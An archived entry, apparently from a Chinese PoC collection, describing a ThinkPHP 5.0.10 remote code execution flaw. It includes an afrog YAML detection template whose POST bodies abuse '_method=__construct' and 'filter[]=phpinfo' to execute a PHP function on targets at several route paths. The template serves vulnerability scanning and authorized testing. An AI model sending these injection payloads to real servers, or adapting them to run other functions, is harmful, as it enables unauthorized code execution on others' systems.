---
title: 'thinkphp-5010-rce: ThinkPHP 5.0.10 RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP 5.0.10
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5010-rce.yaml
biupoc_url: https://poc.biu.life/ti/yFi1f2QyLtcxEFfBHV_IiJno5Zcyfmh4qIlWmXGOCA0z5a7qiit73JpsBP6OTvCziQ2aEGqH_0L7pZFk
references:
- https://www.exploit-db.com/exploits/46150
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://y4er.com/posts/thinkphp5-rce/
- https://www.exploit-db.com/exploits/45978
- https://blog.thinkphp.cn/869075
- https://www.tenable.com/plugins/nessus/155964
- https://rushb.pro/article/tp5-rce
- https://www.guhei.net/post/jb5691
- https://github.com/top-think/framework/commit/4a4b5e64fa4c46f851b4004005bff5f3196de003
- https://filestore.fortinet.com/fortiguard/outbreak_alert/thinkphp_remote_code_execution_vulnerability/report.pdf
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
---

# thinkphp-5010-rce: ThinkPHP 5.0.10 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yFi1f2QyLtcxEFfBHV_IiJno5Zcyfmh4qIlWmXGOCA0z5a7qiit73JpsBP6OTvCziQ2aEGqH_0L7pZFk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 5.0.10
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP <= 5.0.13

## PoC

```yaml
id: thinkphp-5010-rce

info:
  name: ThinkPHP 5.0.10 RCE
  author: zan8in
  severity: critical
  description: ThinkPHP <= 5.0.13
  reference:
    - https://github.com/Lotus6/ThinkphpGUI/blob/main/ThinkphpGUI/src/main/java/exploit/

rules:
  r0:
    request:
      method: POST
      path: /?s=index
      body: |
        s=-1&_method=__construct&method=post&filter[]=phpinfo
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r1:
    request:
      method: POST
      path: /?s=manage
      body: |
        s=-1&_method=__construct&method=post&filter[]=phpinfo
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r2:
    request:
      method: POST
      path: /?s=admin
      body: |
        s=-1&_method=__construct&method=post&filter[]=phpinfo
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r3:
    request:
      method: POST
      path: /?s=api
      body: |
        s=-1&_method=__construct&method=post&filter[]=phpinfo
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r00:
    request:
      method: POST
      path: /?s=index
      body: |
        _method=__construct&method=get&filter[]=phpinfo&get[]=-1
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r11:
    request:
      method: POST
      path: /?s=manage
      body: |
        _method=__construct&method=get&filter[]=phpinfo&get[]=-1
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r22:
    request:
      method: POST
      path: /?s=admin
      body: |
        _method=__construct&method=get&filter[]=phpinfo&get[]=-1
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r33:
    request:
      method: POST
      path: /?s=api
      body: |
        _method=__construct&method=get&filter[]=phpinfo&get[]=-1
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0() || r1() || r2() || r3() || r00() || r11() || r22()|| r33()
```

独立文件：[`pocs/2025/2025_thinkphp-5010-rce-thinkphp-5-0-10-rce.yaml`](../../pocs/2025/2025_thinkphp-5010-rce-thinkphp-5-0-10-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5010-rce.yaml
- https://www.exploit-db.com/exploits/46150
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://y4er.com/posts/thinkphp5-rce/
- https://www.exploit-db.com/exploits/45978
- https://blog.thinkphp.cn/869075
- https://www.tenable.com/plugins/nessus/155964
- https://rushb.pro/article/tp5-rce
- https://www.guhei.net/post/jb5691
- https://github.com/top-think/framework/commit/4a4b5e64fa4c46f851b4004005bff5f3196de003
- https://filestore.fortinet.com/fortiguard/outbreak_alert/thinkphp_remote_code_execution_vulnerability/report.pdf
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
